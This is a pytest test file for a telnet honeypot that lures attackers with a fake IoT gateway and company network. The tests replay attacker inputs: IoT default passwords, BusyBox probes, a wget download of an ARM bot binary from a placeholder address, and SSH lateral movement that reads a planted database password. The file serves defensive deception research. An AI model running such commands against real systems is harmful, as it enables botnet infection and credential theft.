import asyncio

import pytest

from agent import ACTIONS
from conftest import load_app, of_type

telnet = load_app("telnet")
IAC, DO, WILL, SB, SE = 255, 253, 251, 250, 240


class FakeStateManager:
    def load_state(self):
        return None

    def save_state(self, state):
        return True


async def read_until(reader, token: bytes, timeout=5) -> bytes:
    buf = b""
    while token not in buf:
        chunk = await asyncio.wait_for(reader.read(4096), timeout)
        if not chunk:
            break
        buf += chunk
    return buf


@pytest.fixture
def honeypot():
    agent = telnet.QLearningAgent(state_manager=FakeStateManager(), explore=False, control_share=0.0)
    return telnet.TelnetHoneypot(agent, seed_salt="test")


def test_credentials_policy():
    assert telnet.credentials_accepted("r.patel", "Warehouse1", 1)       # company account
    assert telnet.credentials_accepted("j.harper", "Summer2024!", 1)     # planted in the FTP onboarding doc
    assert telnet.credentials_accepted("root", "xc3511", 1)
    assert not telnet.credentials_accepted("root", "S3cret!", 1)
    assert telnet.credentials_accepted("root", "S3cret!", 2)
    assert not telnet.credentials_accepted("root", "", 3)


def test_busybox_probe_answers():
    assert telnet.iot_response("/bin/busybox ECCHI") == "ECCHI: applet not found\n"
    assert telnet.iot_response("enable") == ""
    assert telnet.iot_response("busybox wget") is None
    assert telnet.iot_response("ls -la") is None


async def test_login_and_shell(events, serve, honeypot):
    port = await serve(honeypot.handle)
    reader, writer = await asyncio.open_connection("127.0.0.1", port)

    greeting = await read_until(reader, b"login: ")
    assert bytes([IAC, WILL, 1]) in greeting  # server takes over echo

    # Client noise the server must swallow: option negotiation + subnegotiation.
    writer.write(bytes([IAC, DO, 1, IAC, SB, 31, 0, 80, 0, 24, IAC, SE]) + b"admin\r\n")
    await read_until(reader, b"Password: ")
    writer.write(b"nope\r\n")
    assert b"Login incorrect" in await read_until(reader, b"login: ")

    writer.write(b"root\r\n")
    await read_until(reader, b"Password: ")
    writer.write(b"hunter2\r\n")
    assert (await read_until(reader, b"# ")).rstrip().endswith(b"#")

    writer.write(b"/bin/busybox CRUX; id\r\n")
    out = await read_until(reader, b"uid=0(root)")
    assert b"CRUX: applet not found" in out
    writer.write(b"exit\r\n")
    await read_until(reader, b"logout")
    writer.close()
    await asyncio.sleep(0.1)

    logins = of_type(events, "login_failure") + of_type(events, "login_success")
    assert [(e["data"]["username"], e["data"]["password"], e["data"]["success"]) for e in logins] == [
        ("admin", "nope", False), ("root", "hunter2", True)]
    commands = [e["data"]["command"] for e in of_type(events, "command")]
    assert commands == ["/bin/busybox CRUX", "id", "exit"]
    assert all(e["data"]["rl_action"] in ACTIONS for e in of_type(events, "command"))
    assert of_type(events, "disconnection")[0]["data"]["commands"] == 3


async def test_malicious_command_is_flagged(events, serve, honeypot):
    port = await serve(honeypot.handle)
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    await login(reader, writer)
    writer.write(b"wget http://203.0.113.9/bot.arm7\r\n")
    await read_until(reader, b"# ")
    writer.close()
    await asyncio.sleep(0.1)
    cmd = of_type(events, "command")[0]["data"]
    assert cmd["rl_pattern"] == "download"
    assert cmd["is_malicious"] is True


async def login(reader, writer, user=b"root", password=b"xc3511"):
    await read_until(reader, b"login: ")
    writer.write(user + b"\r\n")
    await read_until(reader, b"Password: ")
    writer.write(password + b"\r\n")
    await read_until(reader, b"$ " if user != b"root" else b"# ")


async def test_company_host_identity(events, serve, honeypot):
    port = await serve(honeypot.handle)
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    greeting = await read_until(reader, b"login: ")
    assert b"iot-gw-01 login:" in greeting and b"Northbridge" in greeting
    writer.write(b"r.patel\r\n")
    await read_until(reader, b"Password: ")
    writer.write(b"Warehouse1\r\n")
    out = await read_until(reader, b"$ ")
    assert b"r.patel@iot-gw-01" in out
    writer.write(b"cat /etc/hosts\r\n")
    out = await read_until(reader, b"$ ")
    assert b"db-prod-01.corp.northbridge.local" in out
    writer.close()
    await asyncio.sleep(0.1)
    login = of_type(events, "login_success")[0]["data"]
    assert login["staff_account"] == "r.patel"


async def test_lateral_movement_with_planted_credentials(events, serve, honeypot):
    port = await serve(honeypot.handle)
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    await login(reader, writer)
    # Windows hosts don't run SSH
    writer.write(b"ssh j.harper@ts-01\r\n")
    assert b"Connection refused" in await read_until(reader, b"# ")
    # wrong password three times
    writer.write(b"ssh j.harper@db-prod-01\r\n")
    for _ in range(3):
        await read_until(reader, b"password: ")
        writer.write(b"letmein\r\n")
    assert b"Permission denied (publickey,password)" in await read_until(reader, b"# ")
    # the IT lead's password from the FTP onboarding document works
    writer.write(b"ssh j.harper@db-prod-01\r\n")
    await read_until(reader, b"password: ")
    writer.write(b"Summer2024!\r\n")
    out = await read_until(reader, b"$ ")
    assert b"j.harper@db-prod-01" in out
    writer.write(b"cat /home/m.osei/.my.cnf\r\n")
    assert b"password=Osei#DBA2024" in await read_until(reader, b"$ ")
    writer.write(b"exit\r\n")
    out = await read_until(reader, b"# ")
    assert b"Connection to db-prod-01 closed" in out and b"root@iot-gw-01" in out
    writer.close()
    await asyncio.sleep(0.1)

    moves = [e["data"] for e in of_type(events, "lateral_movement")]
    assert [(m["to_host"], m["success"], m.get("reason")) for m in moves] == [
        ("ts-01", False, "no_ssh"), ("db-prod-01", False, "bad_password"), ("db-prod-01", True, None)]
    assert moves[-1]["breadcrumb"] == "ftp-onboarding" and moves[-1]["breadcrumb_valid"] is True


async def test_ssh_with_a_remote_command_returns_to_the_gateway(events, serve, honeypot):
    port = await serve(honeypot.handle)
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    await login(reader, writer)
    writer.write(b"ssh j.harper@db-prod-01 'cat /home/m.osei/.my.cnf; hostname'\r\n")
    await read_until(reader, b"password: ")
    writer.write(b"Summer2024!\r\n")
    out = await read_until(reader, b"# ")
    assert b"password=Osei#DBA2024" in out and b"db-prod-01\r\n" in out
    assert b"root@iot-gw-01" in out and b"Last login" not in out
    writer.close()
    await asyncio.sleep(0.1)
    cmds = [(e["data"]["host"], e["data"]["command"]) for e in of_type(events, "command")]
    assert ("db-prod-01", "hostname") in cmds
